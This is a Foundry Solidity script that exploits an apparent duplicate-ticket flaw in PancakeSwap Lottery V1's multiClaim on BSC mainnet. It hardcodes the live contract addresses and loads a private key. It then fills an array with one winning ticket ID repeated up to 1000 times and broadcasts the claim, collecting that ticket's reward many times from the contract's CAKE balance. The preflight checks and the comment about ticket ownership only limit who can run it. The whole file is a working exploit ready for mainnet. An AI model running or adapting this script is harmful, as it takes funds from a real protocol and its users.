// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import "forge-std/Script.sol";
import {console2} from "forge-std/console2.sol";

interface ILotteryV1 {
    function multiClaim(uint256[] calldata tickets) external;
    function getRewardView(uint256 tokenId) external view returns (uint256);
    function issueIndex() external view returns (uint256);
}

interface ILotteryNFT {
    function ownerOf(uint256 tokenId) external view returns (address);
    function getClaimStatus(uint256 tokenId) external view returns (bool);
}

interface IERC20 {
    function balanceOf(address who) external view returns (uint256);
}

/// @title EX-320 PancakeSwap Lottery V1 multiClaim duplicate-ticket broadcast script
/// @notice NO-GO for a fresh attacker: multiClaim requires msg.sender == ownerOf(ticket)
///         for every array entry. This guarded script only executes for the current owner
///         of one of the six unclaimed winning V1 tickets (2164676, 2168392, 2171178,
///         2176941, 2176951, 2176967) at the pinned state. Reads PRIVATE_KEY only from env;
///         never stores keys. Run without --broadcast for simulation/preflight only.
contract BroadcastMultiClaim is Script {
    uint256 constant CHAIN_ID = 56; // BSC mainnet
    address constant V1 = 0x3C3f2049cc17C136a604bE23cF7E42745edf3b91;
    address constant V1_IMPL = 0x1698E1C459c64bcf8f44D9116260080d15d79E09;
    address constant LOTTERY_NFT = 0x5e74094Cd416f55179DBd0E45b1a8ED030e396A1;
    address constant CAKE = 0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e81cE82;
    bytes32 constant IMPL_SLOT = 0x360894a13BA1A3210667c828492Db98dcA3e2076cc3735a920a3ca505d382bbc;

    function run() external {
        require(block.chainid == CHAIN_ID, "WRONG CHAIN: expected BSC mainnet 56");

        uint256 pk = vm.envUint("PRIVATE_KEY");
        address caller = vm.addr(pk);
        uint256 ticketId = vm.envOr("TICKET_ID", uint256(2176941));
        uint256 copies = vm.envOr("COPIES", uint256(84));
        require(copies >= 1 && copies <= 1000, "COPIES out of range 1..1000");

        // ---- Preflight (aborts before any signature/broadcast) ----
        address impl = address(uint160(uint256(vm.load(V1, IMPL_SLOT))));
        require(impl == V1_IMPL, "ABORT: V1 proxy implementation changed");
        require(ILotteryV1(V1).issueIndex() == 499, "ABORT: issueIndex changed from 499");
        address owner = ILotteryNFT(LOTTERY_NFT).ownerOf(ticketId);
        require(owner == caller, "ABORT: sender is not owner of ticketId (no permissionless path)");
        require(!ILotteryNFT(LOTTERY_NFT).getClaimStatus(ticketId), "ABORT: ticket already claimed");
        uint256 reward = ILotteryV1(V1).getRewardView(ticketId);
        require(reward > 0, "ABORT: ticket has zero reward / not winning");
        uint256 total = reward * copies;
        uint256 v1Bal = IERC20(CAKE).balanceOf(V1);
        require(total <= v1Bal, "ABORT: total exceeds V1 CAKE balance; lower COPIES");

        console2.log("chain_id:", block.chainid);
        console2.log("caller (must be ticket owner):", caller);
        console2.log("ticketId:", ticketId);
        console2.log("copies:", copies);
        console2.log("reward per copy (wei CAKE):", reward);
        console2.log("total CAKE out (wei):", total);
        console2.log("V1 CAKE balance (wei):", v1Bal);

        uint256[] memory ids = new uint256[](copies);
        for (uint256 i; i < copies; ++i) ids[i] = ticketId;

        vm.startBroadcast(pk);
        ILotteryV1(V1).multiClaim(ids);
        vm.stopBroadcast();
    }
}
